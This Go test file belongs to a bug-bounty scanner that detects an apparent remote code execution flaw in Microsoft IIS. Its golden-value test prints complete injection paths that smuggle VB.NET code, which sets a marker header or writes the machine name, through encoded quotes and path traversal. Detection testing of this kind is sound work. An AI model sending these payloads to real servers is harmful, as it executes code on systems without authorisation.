package main

import (
	"context"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/noureldinSAF/AutoHunting/netx"
)

// setNetxPolicy sets the AUTOHUNTING_* policy for one test.
func setNetxPolicy(t *testing.T, env map[string]string) {
	t.Helper()
	for _, name := range []string{"AUTOHUNTING_RESOLVE", "AUTOHUNTING_UA", "AUTOHUNTING_HEADERS", "AUTOHUNTING_RATE", "AUTOHUNTING_PROXY", "AUTOHUNTING_EXCLUDE"} {
		t.Setenv(name, env[name])
	}
	netx.Reload()
	t.Cleanup(func() { netx.Reload() })
}

func TestNemPercentEncode(t *testing.T) {
	cases := []struct{ in, safe, want string }{
		{"hello", "", "hello"},
		{"A-Z_~.", "", "A-Z_~."},
		{"\u201d", ":,)=('", "%E2%80%9D"},
		{"\u2028", ":,)=('", "%E2%80%A8"},
		{":,)=('", ":,)=('", ":,)=('"},
		{":,)=('", "", "%3A%2C%29%3D%28%27"},
		{" /#", ":,)=('", "%20%2F%23"},
	}
	for _, tc := range cases {
		if got := nemPercentEncode(tc.in, tc.safe); got != tc.want {
			t.Errorf("nemPercentEncode(%q, %q) = %q, want %q", tc.in, tc.safe, got, tc.want)
		}
	}
}

// The request paths match iisniper byte for byte (golden values made with
// Python's urllib.parse.quote and iisniper's build_path / build_path_dinosn).
func TestNemPathsMatchIisniper(t *testing.T) {
	const wantHeader = `/(X(A))/:%E2%80%9D%2C1%29%E2%80%A8%23If%20P%3D0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8Dim%20r%3DHttpContext.Current.Response%E2%80%A8r.Headers%28%E2%80%9DX-Marker%E2%80%9D%29%3D%E2%80%9DTestMarkerAb%E2%80%9D%E2%80%A8r.End%E2%80%A8End%20Sub%E2%80%A8Sub%20R%28__ctrl%29%E2%80%A8%23Const%20P%3D1%E2%80%A8%23EndIf%E2%80%A8%27'/Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515/default.aspx/ssssssssssssssssssssssssssssssssssssssss/..?\../../../../../../../../../../../../../..?x`
	const wantBody = `/(X(A))/%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8Dim%20r=HttpContext.Current.Response%E2%80%A8r.Write(%E2%80%9DNEMESIIS-R%E2%80%9D)%E2%80%A8r.Write(%E2%80%9DCE:%E2%80%9D)%E2%80%A8r.Write(System.Environment.MachineName)%E2%80%A8r.Flush%E2%80%A8r.End%E2%80%A8End%20Sub%E2%80%A8Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1%E2%80%A8%23EndIf%E2%80%A8'nonce123/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..?\..\..\..\..\..\..\..\..\..\..\..\..\..\..?x`
	if got := nemHeaderPath("TestMarkerAb", nemWinSxS[0]); got != wantHeader {
		t.Errorf("header-marker path:\n got %s\nwant %s", got, wantHeader)
	}
	if got := nemBuildPath(nemWinSxS[0], "nonce123"); got != wantBody {
		t.Errorf("body-marker path:\n got %s\nwant %s", got, wantBody)
	}
}

func TestNemIsIIS(t *testing.T) {
	cases := []struct {
		pr   probeResult
		want bool
	}{
		{probeResult{Server: "Microsoft-IIS/10.0"}, true},
		{probeResult{Server: "Microsoft-HTTPAPI/2.0"}, true},
		{probeResult{Server: "nginx"}, false},
		{probeResult{Server: "Apache"}, false},
		{probeResult{Server: ""}, true}, // hidden: check it
		{probeResult{Server: "cloudflare", Tech: []string{"ASP.NET"}}, true},
		{probeResult{Server: "AkamaiGHost", Tech: []string{"IIS"}}, true},
		{probeResult{Server: "cloudflare", Tech: []string{"WordPress"}}, false},
	}
	for _, tc := range cases {
		if got := nemIsIIS(tc.pr); got != tc.want {
			t.Errorf("nemIsIIS(%+v) = %v, want %v", tc.pr, got, tc.want)
		}
	}
}

// rawServer accepts one connection, records the request head and answers
// 404; it stands for the target or for an HTTP proxy.
func rawServer(t *testing.T) (addr string, head <-chan string) {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { ln.Close() })
	ch := make(chan string, 1)
	go func() {
		c, err := ln.Accept()
		if err != nil {
			return
		}
		defer c.Close()
		_ = c.SetDeadline(time.Now().Add(5 * time.Second))
		var b strings.Builder
		buf := make([]byte, 4096)
		for !strings.Contains(b.String(), "\r\n\r\n") {
			n, err := c.Read(buf)
			b.Write(buf[:n])
			if err != nil {
				break
			}
		}
		ch <- b.String()
		_, _ = io.WriteString(c, "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
	}()
	return ln.Addr().String(), ch
}

// The probe goes through netx (UA, extra headers) and its request line
// carries the path exactly as built: no cleaning of /... or backslashes.
func TestNemRequestLineIsVerbatim(t *testing.T) {
	setNetxPolicy(t, map[string]string{"AUTOHUNTING_UA": "TestUA/1.0", "AUTOHUNTING_HEADERS": "X-Bug-Bounty: tester"})
	addr, head := rawServer(t)
	path := nemBuildPath(nemWinSxS[0], "nonce123")
	tr := netx.Transport()
	client := &http.Client{Timeout: 5 * time.Second, Transport: netx.Wrap(tr), CheckRedirect: netx.NoRedirect}
	base := mustParseURL(t, "http://"+addr)
	if _, _, _, err := nemGet(context.Background(), client, base, path); err != nil {
		t.Fatal(err)
	}
	h := <-head
	if line, _, _ := strings.Cut(h, "\r\n"); line != "GET "+path+" HTTP/1.1" {
		t.Errorf("request line:\n got %q\nwant %q", line, "GET "+path+" HTTP/1.1")
	}
	for _, want := range []string{"\r\nUser-Agent: TestUA/1.0\r\n", "\r\nX-Bug-Bounty: tester\r\n", "\r\nHost: " + addr + "\r\n"} {
		if !strings.Contains(h, want) {
			t.Errorf("request misses %q:\n%s", want, h)
		}
	}
}

// Through an HTTP proxy a plain-http target gets the absolute URI.
func TestNemRequestThroughHTTPProxy(t *testing.T) {
	addr, head := rawServer(t)
	setNetxPolicy(t, map[string]string{"AUTOHUNTING_PROXY": "http://" + addr})
	path := nemHeaderPath("TestMarkerAb", nemWinSxS[0])
	client := &http.Client{Timeout: 5 * time.Second, Transport: netx.Wrap(netx.Transport()), CheckRedirect: netx.NoRedirect}
	base := mustParseURL(t, "http://target.example.test:8080")
	if _, _, _, err := nemGet(context.Background(), client, base, path); err != nil {
		t.Fatal(err)
	}
	want := "GET http://target.example.test:8080" + path + " HTTP/1.1"
	if line, _, _ := strings.Cut(<-head, "\r\n"); line != want {
		t.Errorf("request line:\n got %q\nwant %q", line, want)
	}
}

func mustParseURL(t *testing.T, s string) *url.URL {
	t.Helper()
	u, err := url.Parse(s)
	if err != nil {
		t.Fatal(err)
	}
	return u
}

// nemTarget is a stand-in IIS: vulnerable in one of the two modes, or a
// server that reflects the request everywhere it can.
type nemTarget struct {
	mode     string // "header", "body", "reflect", "none"
	bodyDir  string // the WinSxS directory the body payload works through
	requests atomic.Int32
}

func (n *nemTarget) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	n.requests.Add(1)
	raw := r.RequestURI
	switch n.mode {
	case "header":
		const pre = "%E2%80%9DX-Marker%E2%80%9D%29%3D%E2%80%9D"
		if i := strings.Index(raw, pre); i >= 0 {
			rest := raw[i+len(pre):]
			if j := strings.Index(rest, "%E2%80%9D"); j > 0 {
				w.Header().Set("X-Marker", rest[:j])
			}
		}
	case "body":
		if strings.Contains(raw, "/"+n.bodyDir+"/") && strings.Contains(raw, "r.Write") {
			io.WriteString(w, "NEMESIIS-RCE:WEB01\r\n")
			return
		}
	case "reflect":
		dec, _ := url.PathUnescape(r.URL.EscapedPath())
		w.Header().Set("X-Marker", raw)
		w.Header().Set("X-Path", dec)
		io.WriteString(w, raw+"\n"+dec+"\n"+r.URL.RawQuery)
		return
	}
	http.NotFound(w, r)
}

func TestCheckNemesIISHeaderMarker(t *testing.T) {
	setNetxPolicy(t, nil)
	tgt := &nemTarget{mode: "header"}
	srv := httptest.NewServer(tgt)
	defer srv.Close()
	res := checkNemesIIS(context.Background(), []probeResult{{URL: srv.URL}}, 2, 5*time.Second)
	if len(res) != 1 || !res[0].Vuln || !res[0].Complete || !strings.Contains(res[0].Evidence, "X-Marker") {
		t.Fatalf("result = %+v", res)
	}
	if n := tgt.requests.Load(); n != 1 {
		t.Errorf("%d requests, want 1 (the header-marker request confirms)", n)
	}
	if l := res[0].line(); !strings.HasPrefix(l, srv.URL+"  ") {
		t.Errorf("line does not start with the URL: %q", l)
	}
}

func TestCheckNemesIISBodyMarker(t *testing.T) {
	setNetxPolicy(t, nil)
	tgt := &nemTarget{mode: "body", bodyDir: nemWinSxS[2]}
	srv := httptest.NewServer(tgt)
	defer srv.Close()
	res := checkNemesIIS(context.Background(), []probeResult{{URL: srv.URL}}, 2, 5*time.Second)
	if len(res) != 1 || !res[0].Vuln || res[0].Host != "WEB01" || !res[0].Complete {
		t.Fatalf("result = %+v", res)
	}
	if n := tgt.requests.Load(); n != 4 {
		t.Errorf("%d requests, want 4 (header request + 3 WinSxS paths)", n)
	}
}

// A server that echoes the request path (decoded or not) into the body and
// headers is not a hit: neither marker can appear without the code running.
func TestCheckNemesIISReflectionIsNotAHit(t *testing.T) {
	setNetxPolicy(t, nil)
	for _, mode := range []string{"reflect", "none"} {
		tgt := &nemTarget{mode: mode}
		srv := httptest.NewServer(tgt)
		res := checkNemesIIS(context.Background(), []probeResult{{URL: srv.URL}}, 2, 5*time.Second)
		srv.Close()
		if len(res) != 1 || res[0].Vuln || !res[0].Complete {
			t.Errorf("%s: result = %+v", mode, res)
		}
		if n := int(tgt.requests.Load()); n != 1+len(nemWinSxS) {
			t.Errorf("%s: %d requests, want %d", mode, n, 1+len(nemWinSxS))
		}
	}
}

// A host that does not answer is not recorded as checked, and is given up
// after a few failed requests.
func TestCheckNemesIISUnreachableIsIncomplete(t *testing.T) {
	setNetxPolicy(t, nil)
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	var conns atomic.Int32
	go func() {
		for {
			c, err := ln.Accept()
			if err != nil {
				return
			}
			conns.Add(1)
			c.Close() // drop every connection
		}
	}()
	defer ln.Close()
	res := checkNemesIIS(context.Background(), []probeResult{{URL: "http://" + ln.Addr().String()}}, 2, 5*time.Second)
	if len(res) != 1 || res[0].Vuln || res[0].Complete {
		t.Fatalf("result = %+v", res)
	}
	if n := conns.Load(); n > nemMaxErrors+1 {
		t.Errorf("%d connections, want at most %d", n, nemMaxErrors+1)
	}
}

// An excluded host gets no request at all.
func TestCheckNemesIISHonoursExclusions(t *testing.T) {
	excl := filepath.Join(t.TempDir(), "exclude.txt")
	if err := os.WriteFile(excl, []byte("127.0.0.1\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	setNetxPolicy(t, map[string]string{"AUTOHUNTING_EXCLUDE": excl})
	tgt := &nemTarget{mode: "header"}
	srv := httptest.NewServer(tgt)
	defer srv.Close()
	res := checkNemesIIS(context.Background(), []probeResult{{URL: srv.URL}}, 2, 5*time.Second)
	if len(res) != 1 || res[0].Vuln || res[0].Complete {
		t.Errorf("result = %+v", res)
	}
	if n := tgt.requests.Load(); n != 0 {
		t.Errorf("%d requests sent to an excluded host", n)
	}
}

// A cancelled check marks nothing as checked.
func TestCheckNemesIISCancelled(t *testing.T) {
	setNetxPolicy(t, nil)
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	var mu sync.Mutex
	hit := false
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		hit = true
		mu.Unlock()
	}))
	defer srv.Close()
	res := checkNemesIIS(ctx, []probeResult{{URL: srv.URL}, {URL: srv.URL + "0"}}, 1, time.Second)
	for _, r := range res {
		if r.Complete || r.Vuln {
			t.Errorf("cancelled result = %+v", r)
		}
	}
	mu.Lock()
	defer mu.Unlock()
	if hit {
		t.Error("a cancelled check sent a request")
	}
}
